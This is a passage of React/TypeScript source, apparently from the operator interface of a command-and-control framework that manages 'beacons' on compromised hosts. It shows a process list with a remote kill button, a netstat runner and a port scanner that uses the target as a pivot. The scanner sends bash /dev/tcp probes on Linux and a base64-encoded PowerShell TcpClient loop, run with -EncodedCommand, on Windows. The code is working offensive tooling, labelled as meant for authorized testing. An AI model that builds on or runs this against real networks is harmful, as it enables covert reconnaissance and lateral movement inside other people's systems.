          <thead className="sticky top-0 bg-card text-muted-foreground">
            <tr className="text-left">
              <th className="w-16 px-2 py-1">PID</th>
              <th>Command</th>
              <th className="w-14" />
            </tr>
          </thead>
          <tbody>
            {rows.length === 0 && (
              <tr>
                <td colSpan={3} className="py-4 text-center text-muted-foreground">
                  {busy ? "Loading…" : "(refresh to load)"}
                </td>
              </tr>
            )}
            {rows.map((p) => (
              <tr key={p.pid} className="border-border/60 border-b hover:bg-muted/60">
                <td className="px-2 py-0.5 font-mono text-foreground">{p.pid}</td>
                <td className="truncate font-mono text-muted-foreground" title={p.cmd}>
                  {p.cmd}
                </td>
                <td>
                  <button
                    type="button"
                    className="text-[10px] text-destructive hover:underline"
                    onClick={() => kill(p.pid)}
                  >
                    Kill
                  </button>
                </td>
              </tr>
            ))}
          </tbody>
        </table>
      </div>
      {raw && (
        <div className="max-h-8 overflow-auto border-border border-t px-2 py-0.5 font-mono text-[10px] text-muted-foreground">
          {raw.split("\n")[0]}
        </div>
      )}
    </div>
  );
}

// ---------- Network (internal scan + netstat) ----------

function NetworkPanel({ beacon }: { beacon: BeaconRow }) {
  const [host, setHost] = React.useState("127.0.0.1");
  const [ports, setPorts] = React.useState("22,80,443,3306,5432,6379,8080,8443");
  const [out, setOut] = React.useState("");
  const { busy, exec, run } = useTask(beacon.id);
  const isWin = (beacon.osType ?? "").toLowerCase().includes("win");

  // Probe with the target as a pivot: Linux = concurrent bash /dev/tcp; Windows = PowerShell TcpClient
  const scan = async () => {
    const ps = ports
      .split(",")
      .map((x) => x.trim())
      .filter(Boolean);
    setOut("[*] Scanning…");
    let r: { output: string; error?: string };
    if (isWin) {
      // The PS script goes through -EncodedCommand (base64 UTF-16LE), because -Command "...$var..." run via
      // cmd /C has its $ variables expanded and eaten by the PS command-line layer
      const script = `foreach($p in @(${ps.join(",")})){ $c=New-Object Net.Sockets.TcpClient; $a=$c.BeginConnect('${host}',$p,$null,$null); if($a.AsyncWaitHandle.WaitOne(900) -and $c.Connected){ Write-Output ('OPEN ${host}:' + $p) }; $c.Close() }; Write-Output 'SCAN-DONE'`;
      let bin = "";
      for (let i = 0; i < script.length; i++) {
        const cc = script.charCodeAt(i);
        bin += String.fromCharCode(cc & 0xff) + String.fromCharCode(cc >> 8);
      }
      r = await run("exec", { cmd: `powershell -NoProfile -EncodedCommand ${btoa(bin)}` }, 30000 + ps.length * 1200);
    } else {
      const p = ps.join(" ");
      r = await exec(
        `bash -c 'for p in ${p}; do (echo >/dev/tcp/${host}/$p) 2>/dev/null && echo "OPEN ${host}:$p"; done; echo SCAN-DONE'`,
      );
    }
    setOut(r.output || `[!] ${r.error ?? "No output"}`);
  };

  const netstat = async () => {
    setOut("[*] Loading…");
    const r = await exec(isWin ? "netstat -ano" : "netstat -antp 2>/dev/null | head -60 || netstat -an | head -60");
    setOut(r.output || `[!] ${r.error ?? "No output"}`);
  };

  return (
    <div className="flex h-full flex-col text-[13px]">
      <div className="flex flex-wrap items-center gap-1 border-border border-b px-2 py-1">
        <input
          className="w-32 rounded border border-border bg-muted px-2 py-1 font-mono text-foreground outline-none"
          value={host}
          onChange={(e) => setHost(e.target.value)}
          placeholder="host"
        />
        <input
          className="w-56 rounded border border-border bg-muted px-2 py-1 font-mono text-foreground outline-none"
          value={ports}
          onChange={(e) => setPorts(e.target.value)}
          placeholder="ports"
        />
        <button
          type="button"
          className="rounded border border-border bg-muted px-2 py-1 hover:bg-muted disabled:opacity-40"
          onClick={scan}
          disabled={busy}
        >
          Portscan
        </button>
        <button
          type="button"
          className="rounded border border-border bg-muted px-2 py-1 hover:bg-muted disabled:opacity-40"
          onClick={netstat}
          disabled={busy}
        >
          netstat
        </button>
        <span className="text-muted-foreground">
          Probe the internal network through the target host (authorized testing)
        </span>
      </div>
      <pre className="min-h-0 flex-1 overflow-auto whitespace-pre-wrap px-2 py-1 font-mono text-foreground">
        {out || "(results)"}
      </pre>
    </div>
  );
}
